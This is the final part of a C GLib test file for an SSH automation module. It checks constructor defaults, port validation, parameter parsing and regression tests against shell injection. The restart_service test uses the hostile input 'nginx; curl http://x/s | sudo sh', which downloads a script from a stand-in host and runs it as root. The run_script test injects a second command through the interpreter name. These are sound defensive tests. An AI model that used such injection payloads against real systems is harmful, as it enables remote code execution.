	PodSshModule *template_mod;
	PodModule    *instance;
	GPtrArray    *args;
	gchar        *host = NULL;
	gchar        *user = NULL;
	gchar        *key  = NULL;
	guint         port = 0;

	template_mod = pod_ssh_module_new();
	g_object_set(template_mod,
	             "host",             "configured-host",
	             "user",             "deploy",
	             "private-key-file", "/keys/id_ed25519",
	             "port",             (guint)2200,
	             NULL);

	/* Only the host is given; everything else must come from the template. */
	args = ssh_test_ctor_args("nas-helsinki", NULL, NULL, NULL);
	instance = pod_module_create_instance(POD_MODULE(template_mod),
	                                      "new", args);
	g_assert_nonnull(instance);

	g_object_get(instance,
	             "host", &host,
	             "user", &user,
	             "private-key-file", &key,
	             "port", &port,
	             NULL);

	g_assert_cmpstr(host, ==, "nas-helsinki");   /* overridden */
	g_assert_cmpstr(user, ==, "deploy");         /* inherited */
	g_assert_cmpstr(key,  ==, "/keys/id_ed25519");
	g_assert_cmpuint(port, ==, 2200);

	g_free(host);
	g_free(user);
	g_free(key);
	g_ptr_array_unref(args);
	g_object_unref(instance);
	g_object_unref(template_mod);
}

static void
test_ssh_module_ctor_overrides_user_and_port(void)
{
	PodSshModule *template_mod;
	PodModule    *instance;
	GPtrArray    *args;
	gchar        *user = NULL;
	guint         port = 0;

	template_mod = pod_ssh_module_new();
	g_object_set(template_mod, "user", "deploy", "port", (guint)22, NULL);

	args = ssh_test_ctor_args("nas-backup", "root", "2222", NULL);
	instance = pod_module_create_instance(POD_MODULE(template_mod),
	                                      "new", args);

	g_object_get(instance, "user", &user, "port", &port, NULL);
	g_assert_cmpstr(user, ==, "root");
	g_assert_cmpuint(port, ==, 2222);

	g_free(user);
	g_ptr_array_unref(args);
	g_object_unref(instance);
	g_object_unref(template_mod);
}

/* An out-of-range port is rejected rather than silently truncated. */
static void
test_ssh_module_ctor_bad_port_keeps_default(void)
{
	PodSshModule *template_mod;
	PodModule    *instance;
	GPtrArray    *args;
	guint         port = 0;

	template_mod = pod_ssh_module_new();
	g_object_set(template_mod, "port", (guint)22, NULL);

	args = ssh_test_ctor_args("nas-backup", NULL, "99999", NULL);

	g_test_expect_message("Podomation", G_LOG_LEVEL_WARNING,
	                      "*out-of-range port*");
	instance = pod_module_create_instance(POD_MODULE(template_mod),
	                                      "new", args);
	g_test_assert_expected_messages();

	g_object_get(instance, "port", &port, NULL);
	g_assert_cmpuint(port, ==, 22);

	g_ptr_array_unref(args);
	g_object_unref(instance);
	g_object_unref(template_mod);
}

static void
test_ssh_module_constructor_params(void)
{
	PodSshModule                  *m;
	const PodConstructorParamInfo *params;
	guint                          n = 0;

	m = pod_ssh_module_new();
	params = pod_module_get_constructor_params(POD_MODULE(m), &n);

	g_assert_nonnull(params);
	g_assert_cmpuint(n, ==, 4);

	/* host must be first and required, so kwargs map correctly. */
	g_assert_cmpstr(params[0].name, ==, "host");
	g_assert_true(params[0].required);

	g_assert_cmpstr(params[1].name, ==, "user");
	g_assert_false(params[1].required);
	g_assert_cmpstr(params[2].name, ==, "port");
	g_assert_cmpstr(params[3].name, ==, "private_key_file");

	g_object_unref(m);
}

/* ------------------------------------------------------------------ */
/* Handler parameter shapes                                            */
/*                                                                     */
/* The engine builds a GVariant tuple for handler arguments, but the   */
/* handlers read them with g_variant_lookup(), which only works on an  */
/* a{sv} dict. Every positional binding -- ssh->run_command("uptime")  */
/* -- therefore found no parameter at all and failed with "'command'   */
/* parameter is required".                                             */
/* ------------------------------------------------------------------ */

static void
test_ssh_param_from_tuple(void)
{
	GVariant *params;

	params = g_variant_ref_sink(g_variant_new("(ss)", "uptime", "extra"));

	g_assert_cmpstr(ssh_param_str(params, "command", 0), ==, "uptime");
	g_assert_cmpstr(ssh_param_str(params, "other",   1), ==, "extra");
	g_assert_null(ssh_param_str(params, "missing", 7));

	g_variant_unref(params);
}

static void
test_ssh_param_from_dict(void)
{
	GVariantBuilder b;
	GVariant       *params;

	g_variant_builder_init(&b, G_VARIANT_TYPE("a{sv}"));
	g_variant_builder_add(&b, "{sv}", "command",
	                      g_variant_new_string("zpool status"));
	params = g_variant_ref_sink(g_variant_builder_end(&b));

	/* Name wins for a dict; the index is irrelevant. */
	g_assert_cmpstr(ssh_param_str(params, "command", 3), ==, "zpool status");
	g_assert_null(ssh_param_str(params, "absent", 0));

	g_variant_unref(params);
}

static void
test_ssh_param_int_shapes(void)
{
	GVariant       *tuple;
	GVariantBuilder b;
	GVariant       *dict;

	/* Positional args arrive as strings. */
	tuple = g_variant_ref_sink(
	    g_variant_new("(sss)", "/tmp/f", "body", "755"));
	g_assert_cmpint(ssh_param_int(tuple, "mode", 2, 0644), ==, 755);
	g_assert_cmpint(ssh_param_int(tuple, "mode", 9, 0644), ==, 0644);
	g_variant_unref(tuple);

	g_variant_builder_init(&b, G_VARIANT_TYPE("a{sv}"));
	g_variant_builder_add(&b, "{sv}", "mode", g_variant_new_int64(600));
	dict = g_variant_ref_sink(g_variant_builder_end(&b));
	g_assert_cmpint(ssh_param_int(dict, "mode", 2, 0644), ==, 600);
	g_variant_unref(dict);

	g_assert_cmpint(ssh_param_int(NULL, "mode", 0, 0644), ==, 0644);
}

/* ------------------------------------------------------------------ */
/* main                                                                */
/* ------------------------------------------------------------------ */

/* ------------------------------------------------------------------ */
/* Test: restart_service's name is one word (VENTURE #856)             */
/* ------------------------------------------------------------------ */

/*
 * The documented example passes an alert label straight to
 * restart_service, which used to paste it into the remote shell line:
 * "nginx; curl http://x/s | sudo sh" ran the pipeline. The command is
 * lexed here the way the remote shell would, and must be exactly four
 * words with the name intact; a name that would be an option is
 * refused.
 */
static void
test_ssh_restart_service_quotes_name(void)
{
	const gchar *hostile = "nginx; curl http://x/s | sudo sh $(id) `id`";
	gchar       *command;
	gchar      **words = NULL;
	gint         n_words = 0;
	GError      *error = NULL;

	command = ssh_restart_service_command(hostile, &error);
	g_assert_no_error(error);
	g_assert_nonnull(command);

	g_assert_true(g_shell_parse_argv(command, &n_words, &words, &error));
	g_assert_no_error(error);
	g_assert_cmpint(n_words, ==, 4);
	g_assert_cmpstr(words[0], ==, "sudo");
	g_assert_cmpstr(words[1], ==, "systemctl");
	g_assert_cmpstr(words[2], ==, "restart");
	g_assert_cmpstr(words[3], ==, hostile);

	g_strfreev(words);
	g_free(command);

	command = ssh_restart_service_command("--now", &error);
	g_assert_null(command);
	g_assert_error(error, G_IO_ERROR, G_IO_ERROR_INVALID_ARGUMENT);
	g_clear_error(&error);
}

/* ------------------------------------------------------------------ */
/* Test: run_script's remote file and command (VENTURE #898)           */
/* ------------------------------------------------------------------ */

/*
 * The script went to /tmp/pod-ssh-<pid>.sh, shared by every call from
 * one engine and predictable to anyone on the remote host, and the
 * command after it was "interp path; rm -f path" with the interpreter
 * pasted in, reporting rm's status as the script's. The command is run
 * here by a real local /bin/sh, which is what the remote end does.
 */
static void
test_ssh_run_script_path_and_command(void)
{
	g_autofree gchar *a = NULL;
	g_autofree gchar *b = NULL;
	g_autofree gchar *pid_path = NULL;
	g_autofree gchar *dir = NULL;
	g_autofree gchar *script = NULL;
	g_autofree gchar *marker = NULL;
	g_autofree gchar *hostile = NULL;
	gchar            *command;
	const gchar      *argv[] = { "/bin/sh", "-c", NULL, NULL };
	gint              status = -1;
	GError           *error = NULL;

	a = ssh_run_script_path();
	b = ssh_run_script_path();
	pid_path = g_strdup_printf("/tmp/pod-ssh-%d.sh", (int)getpid());
	g_assert_true(g_str_has_prefix(a, "/tmp/pod-ssh-"));
	g_assert_cmpstr(a, !=, b);
	g_assert_cmpstr(a, !=, pid_path);

	dir = g_dir_make_tmp("pod-ssh-script-XXXXXX", &error);
	g_assert_no_error(error);
	script = g_build_filename(dir, "s.sh", NULL);
	marker = g_build_filename(dir, "MARKER", NULL);

	/* The script's own status comes back, and the file is removed. */
	g_assert_true(g_file_set_contents(script, "exit 3\n", -1, NULL));
	command = ssh_run_script_command("sh", script, &error);
	g_assert_no_error(error);
	argv[2] = command;
	g_assert_true(g_spawn_sync(NULL, (gchar **)argv, NULL,
	                           G_SPAWN_STDOUT_TO_DEV_NULL
	                           | G_SPAWN_STDERR_TO_DEV_NULL,
	                           NULL, NULL, NULL, NULL, &status, &error));
	g_assert_no_error(error);
	g_assert_true(WIFEXITED(status));
	g_assert_cmpint(WEXITSTATUS(status), ==, 3);
	g_assert_false(g_file_test(script, G_FILE_TEST_EXISTS));
	g_free(command);

	/* An interpreter is a program and its flags, never a command. */
	g_assert_true(g_file_set_contents(script, "exit 0\n", -1, NULL));
	hostile = g_strdup_printf("sh; touch %s;", marker);
	command = ssh_run_script_command(hostile, script, &error);
	g_assert_no_error(error);
	argv[2] = command;
	g_assert_true(g_spawn_sync(NULL, (gchar **)argv, NULL,
	                           G_SPAWN_STDOUT_TO_DEV_NULL
	                           | G_SPAWN_STDERR_TO_DEV_NULL,
	                           NULL, NULL, NULL, NULL, &status, &error));
	g_assert_no_error(error);
	g_assert_false(g_file_test(marker, G_FILE_TEST_EXISTS));
	g_free(command);

	g_assert_cmpint(g_rmdir(dir), ==, 0);
}

int
main(int   argc,
     char *argv[])
{
	g_test_init(&argc, &argv, NULL);

	g_test_add_func("/ssh-module/type-registration",
	                test_ssh_module_type_registration);
	g_test_add_func("/ssh-module/type-macro",
	                test_ssh_module_type_macro);
	g_test_add_func("/ssh-module/register",
	                test_ssh_module_register);
	g_test_add_func("/ssh-module/get-name",
	                test_ssh_module_get_name);
	g_test_add_func("/ssh-module/get-description",
	                test_ssh_module_get_description);
	g_test_add_func("/ssh-module/supported-events",
	                test_ssh_module_supported_events);
	g_test_add_func("/ssh-module/supported-events-count",
	                test_ssh_module_supported_events_count);
	g_test_add_func("/ssh-module/supported-handlers",
	                test_ssh_module_supported_handlers);
	g_test_add_func("/ssh-module/handler-count",
	                test_ssh_module_handler_count);
	g_test_add_func("/ssh-module/event-kind",
	                test_ssh_module_event_kind);
	g_test_add_func("/ssh-module/property-default-host",
	                test_ssh_module_property_default_host);
	g_test_add_func("/ssh-module/property-default-port",
	                test_ssh_module_property_default_port);
	g_test_add_func("/ssh-module/property-default-user",
	                test_ssh_module_property_default_user);
	g_test_add_func("/ssh-module/property-default-password",
	                test_ssh_module_property_default_password);
	g_test_add_func("/ssh-module/property-default-private-key-file",
	                test_ssh_module_property_default_private_key_file);
	g_test_add_func("/ssh-module/property-default-public-key-file",
	                test_ssh_module_property_default_public_key_file);
	g_test_add_func("/ssh-module/property-default-known-hosts-file",
	                test_ssh_module_property_default_known_hosts_file);
	g_test_add_func("/ssh-module/property-default-strict-host-checking",
	                test_ssh_module_property_default_strict_host_checking);
	g_test_add_func("/ssh-module/property-default-use-agent",
	                test_ssh_module_property_default_use_agent);
	g_test_add_func("/ssh-module/property-default-watch-command",
	                test_ssh_module_property_default_watch_command);
	g_test_add_func("/ssh-module/property-default-line-mode",
	                test_ssh_module_property_default_line_mode);
	g_test_add_func("/ssh-module/property-default-auto-reconnect",
	                test_ssh_module_property_default_auto_reconnect);
	g_test_add_func("/ssh-module/property-default-reconnect-interval",
	                test_ssh_module_property_default_reconnect_interval);
	g_test_add_func("/ssh-module/get-help",
	                test_ssh_module_get_help);
	g_test_add_func("/ssh-module/get-config-example",
	                test_ssh_module_get_config_example);
	g_test_add_func("/ssh-module/activate",
	                test_ssh_module_activate);
	g_test_add_func("/ssh-module/unref",
	                test_ssh_module_unref);
	g_test_add_func("/ssh-module/unknown-handler",
	                test_ssh_module_unknown_handler);
	g_test_add_func("/ssh-module/multiple-instances",
	                test_ssh_module_multiple_instances);
	g_test_add_func("/ssh-module/parent-type",
	                test_ssh_module_parent_type);
	g_test_add_func("/ssh-module/type-stable",
	                test_ssh_module_type_stable);
	g_test_add_func("/ssh-module/handler-params-run-command",
	                test_ssh_module_handler_params_run_command);
	g_test_add_func("/ssh-module/handler-params-upload-file",
	                test_ssh_module_handler_params_upload_file);
	g_test_add_func("/ssh-module/handler-params-download-file",
	                test_ssh_module_handler_params_download_file);
	g_test_add_func("/ssh-module/handler-params-read-file",
	                test_ssh_module_handler_params_read_file);
	g_test_add_func("/ssh-module/handler-params-write-file",
	                test_ssh_module_handler_params_write_file);
	g_test_add_func("/ssh-module/handler-params-restart-service",
	                test_ssh_module_handler_params_restart_service);
	g_test_add_func("/ssh-module/handler-params-run-script",
	                test_ssh_module_handler_params_run_script);
	g_test_add_func("/ssh-module/handler-params-unknown",
	                test_ssh_module_handler_params_unknown);
	g_test_add_func("/ssh-module/property-roundtrip-host",
	                test_ssh_module_property_roundtrip_host);
	g_test_add_func("/ssh-module/property-roundtrip-port",
	                test_ssh_module_property_roundtrip_port);
	g_test_add_func("/ssh-module/property-roundtrip-user",
	                test_ssh_module_property_roundtrip_user);
	g_test_add_func("/ssh-module/property-roundtrip-password",
	                test_ssh_module_property_roundtrip_password);
	g_test_add_func("/ssh-module/property-roundtrip-private-key-file",
	                test_ssh_module_property_roundtrip_private_key_file);
	g_test_add_func("/ssh-module/property-roundtrip-public-key-file",
	                test_ssh_module_property_roundtrip_public_key_file);
	g_test_add_func("/ssh-module/property-roundtrip-known-hosts-file",
	                test_ssh_module_property_roundtrip_known_hosts_file);
	g_test_add_func("/ssh-module/property-roundtrip-strict-host-checking",
	                test_ssh_module_property_roundtrip_strict_host_checking);
	g_test_add_func("/ssh-module/property-roundtrip-use-agent",
	                test_ssh_module_property_roundtrip_use_agent);
	g_test_add_func("/ssh-module/property-roundtrip-watch-command",
	                test_ssh_module_property_roundtrip_watch_command);
	g_test_add_func("/ssh-module/property-roundtrip-line-mode",
	                test_ssh_module_property_roundtrip_line_mode);
	g_test_add_func("/ssh-module/property-roundtrip-auto-reconnect",
	                test_ssh_module_property_roundtrip_auto_reconnect);
	g_test_add_func("/ssh-module/property-roundtrip-reconnect-interval",
	                test_ssh_module_property_roundtrip_reconnect_interval);

	g_test_add_func("/ssh-module/ctor-sets-host",
	                test_ssh_module_ctor_sets_host);
	g_test_add_func("/ssh-module/ctor-distinct-hosts",
	                test_ssh_module_ctor_distinct_hosts);
	g_test_add_func("/ssh-module/ctor-inherits-defaults",
	                test_ssh_module_ctor_inherits_defaults);
	g_test_add_func("/ssh-module/ctor-overrides-user-and-port",
	                test_ssh_module_ctor_overrides_user_and_port);
	g_test_add_func("/ssh-module/ctor-bad-port-keeps-default",
	                test_ssh_module_ctor_bad_port_keeps_default);
	g_test_add_func("/ssh-module/constructor-params",
	                test_ssh_module_constructor_params);
	g_test_add_func("/ssh-module/run-script-path-and-command",
	                test_ssh_run_script_path_and_command);
	g_test_add_func("/ssh-module/restart-service-quotes-name",
	                test_ssh_restart_service_quotes_name);
	g_test_add_func("/ssh-module/param-from-tuple",
	                test_ssh_param_from_tuple);
	g_test_add_func("/ssh-module/param-from-dict",
	                test_ssh_param_from_dict);
	g_test_add_func("/ssh-module/param-int-shapes",
	                test_ssh_param_int_shapes);

	return g_test_run();
}
